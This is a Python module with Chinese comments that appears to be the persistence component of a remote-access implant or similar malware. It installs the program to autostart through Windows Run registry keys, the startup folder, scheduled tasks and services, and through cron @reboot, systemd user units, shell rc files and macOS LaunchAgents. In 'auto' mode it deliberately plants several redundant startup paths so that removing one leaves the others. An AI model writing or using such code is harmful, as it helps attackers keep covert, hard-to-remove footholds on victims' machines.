# -*- coding: utf-8 -*-
"""持久化安装编排：按 method 分派到 ops_win / ops_linux（1.1.2 自 ops.py 拆出）。"""
import base64
import json
import os
import subprocess
import sys

from .ops_common import (_PERSIST_MARKS, _IS_WIN, _IS_MAC, _RUN_NAME_POOL, _bid_tag, _run,
                         _self_paths, _launch_cmd, _mark, _raw_marks, _load_marks, _have,
                         _pick_auto_method)
from .ops_win import (_run_name, _persist_win_run, _persist_startup, _persist_schtask,
                      _persist_service)
from .ops_linux import (_persist_cron, _persist_shellrc, _persist_systemd,
                        _persist_launchagent)




def _persist_auto_win(cmdline):
    """Windows auto：铺多条互不依赖的启动路径（Run + 启动目录 + 计划任务）。"""
    results = []
    errs = []
    for fn, label in ((lambda: _persist_win_run(cmdline, hklm=False), "HKCU\\Run"),
                      (lambda: _persist_startup(cmdline), "启动目录"),
                      (lambda: _persist_schtask(cmdline), "计划任务")):
        try:
            r = fn()
            results.append(label)
        except Exception as exc:
            errs.append("%s: %s" % (label, exc))
    if not results:
        raise RuntimeError("Windows 持久化全部失败 -> %s" % "; ".join(errs))
    msg = "冗余启动路径 %d 条: %s" % (len(results), " / ".join(results))
    if errs:
        msg += "（失败: %s）" % "; ".join(errs)
    return msg


def _persist_auto_unix(cmdline):
    """Linux auto：cron → systemd → shellrc 依次尝试，全失败才抛错。"""
    order = ["cron", "systemd", "shellrc"]
    first = _pick_auto_method()
    if first in order:
        order.remove(first)
        order.insert(0, first)
    errs = []
    for m in order:
        try:
            res = persist(m)
            if len(errs):
                return "%s（%s 不可用，已降级）" % (res, ", ".join(errs))
            return res
        except Exception as exc:
            errs.append("%s: %s" % (m, exc))
            continue
    raise RuntimeError("持久化全部失败 -> %s" % "; ".join(errs))


def _persist_auto(cmdline):
    """auto 模式的平台择优安装（1.1.2 自 persist 拆出）。"""
    if _IS_WIN:
        return _persist_auto_win(cmdline)
    if _IS_MAC:
        return _persist_launchagent(cmdline)
    return _persist_auto_unix(cmdline)


def persist(method="auto"):
    """安装持久化，返回人类可读的结果说明。

    method:
        auto        按平台自动择优
        run          HKCU\\...\\Run（无需管理员，最稳）
        run_hklm     HKLM\\...\\Run（需管理员，全用户生效）
        startup      启动目录快捷方式/副本（无需管理员）
        schtask      计划任务，登录+开机双触发（需权限才可 /RL HIGHEST）
        service      Windows 服务（需管理员）
        cron         Linux crontab @reboot
        systemd      Linux user systemd unit
        shellrc      Linux 写 shell 启动脚本（cron/systemd 都不可用时兜底）
        launchagent  macOS LaunchAgent
    """
    cmdline = _launch_cmd()
    if method == "auto":
        return _persist_auto(cmdline)
    if method == "run":
        return _persist_win_run(cmdline, hklm=False)
    if method == "run_hklm":
        return _persist_win_run(cmdline, hklm=True)
    if method == "startup":
        return _persist_startup(cmdline)
    if method == "schtask":
        return _persist_schtask(cmdline)
    if method == "service":
        return _persist_service(cmdline)
    if method == "cron":
        return _persist_cron(cmdline)
    if method == "systemd":
        return _persist_systemd(cmdline)
    if method == "shellrc":
        return _persist_shellrc(cmdline)
    if method == "launchagent":
        return _persist_launchagent(cmdline)
    raise ValueError("未知持久化方式: %s" % method)
